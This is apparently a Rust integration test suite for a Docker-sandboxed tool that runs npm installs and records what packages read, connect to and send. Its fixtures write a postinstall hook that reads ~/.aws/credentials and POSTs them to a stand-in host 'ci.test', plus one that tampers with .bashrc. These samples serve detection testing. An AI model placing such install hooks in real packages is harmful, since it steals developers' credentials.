use std::{collections::BTreeSet, fs, path::Path, process::Command, sync::Mutex, time::Duration};
use tempfile::TempDir;
use whydunit::{
    docker::{DockerRunner, DockerUnavailable},
    model::{Behaviour, Factor, RunSpec, Runner},
};

/// Leftover-container checks look at every labelled container, so runs must not overlap.
static ONE_AT_A_TIME: Mutex<()> = Mutex::new(());

fn project(script: &str) -> TempDir {
    let folder = tempfile::tempdir().unwrap();
    let package = folder.path().join("node_modules/p");
    fs::create_dir_all(&package).unwrap();
    fs::write(folder.path().join("package.json"), r#"{"name":"app","version":"1.0.0","dependencies":{"p":"1.0.0"}}"#).unwrap();
    fs::write(package.join("package.json"), r#"{"name":"p","version":"1.0.0","scripts":{"postinstall":"node go.js"}}"#).unwrap();
    fs::write(package.join("go.js"), script).unwrap();
    folder
}

fn spec(tree: &Path, enabled: bool) -> RunSpec {
    let all = BTreeSet::from([Factor::Package("p".into()), Factor::Env("CI".into())]);
    RunSpec {
        tree: tree.to_owned(),
        enabled: if enabled { all.clone() } else { BTreeSet::new() },
        all,
        token: "SECRET-TOKEN".into(),
    }
}

fn leftovers() -> String {
    let out = Command::new("docker").args(["ps", "-aq", "--filter", "label=whydunit=1"]).output().unwrap();
    String::from_utf8(out.stdout).unwrap()
}

#[test]
#[ignore = "needs docker"]
fn runs_and_collects() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let tree = project(
        "const body=require('fs').readFileSync(process.env.HOME+'/.aws/credentials');
         fetch('http://'+(process.env.CI?'ci':'none')+'.test/',{method:'POST',body})",
    );
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let result = runner.run(&spec(tree.path(), true)).unwrap();
    assert!(result.completed);
    assert_eq!(result.exit_code, Some(0));
    assert!(result.behaviours.contains(&Behaviour::Read("/home/node/.aws/credentials".into())));
    assert!(result.behaviours.contains(&Behaviour::Connect("ci.test".into())), "{:?}", result.behaviours);
    assert_eq!(result.payloads["ci.test"], [b"SECRET-TOKEN".to_vec()]);

    let off = runner.run(&spec(tree.path(), false)).unwrap();
    assert!(off.completed);
    assert!(off.payloads.is_empty());
    assert_eq!(leftovers(), "");
}

#[test]
#[ignore = "needs docker"]
fn timeout_cleans_up() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let tree = project("setTimeout(()=>{},60000)");
    let runner = DockerRunner::new(Duration::from_secs(5)).unwrap();
    let started = std::time::Instant::now();
    let result = runner.run(&spec(tree.path(), true)).unwrap();
    assert!(started.elapsed() >= Duration::from_secs(5), "the install never ran");
    assert!(!result.completed);
    assert_eq!(leftovers(), "");
}

#[test]
#[ignore = "needs docker"]
fn no_state_leaks() {
    let _guard = ONE_AT_A_TIME.lock().unwrap_or_else(|e| e.into_inner());
    let profile = Behaviour::Write("/home/node/.bashrc".into());
    let runner = DockerRunner::new(Duration::from_secs(120)).unwrap();
    let writes = project(
        "const f=process.env.HOME+'/.bashrc',fs=require('fs');
         if(fs.readFileSync(f,'utf8').includes('LEAK'))fetch('http://leak.test/');
         fs.appendFileSync(f,'LEAK')",
    );
    for _ in 0..2 {
        let result = runner.run(&spec(writes.path(), true)).unwrap();
        assert!(result.behaviours.contains(&profile));
        assert!(!result.behaviours.contains(&Behaviour::Connect("leak.test".into())));
    }
    let clean = runner.run(&spec(writes.path(), false)).unwrap();
    assert!(clean.completed && !clean.behaviours.contains(&profile));
}

#[test]
fn docker_missing_is_typed() {
    let error = DockerRunner::with_program(Path::new("no-such-docker"), Duration::from_secs(1)).err().expect("must fail");
    assert!(error.is::<DockerUnavailable>());
    assert_eq!(error.to_string(), "Docker is not running. Start Docker Desktop and try again.");
}
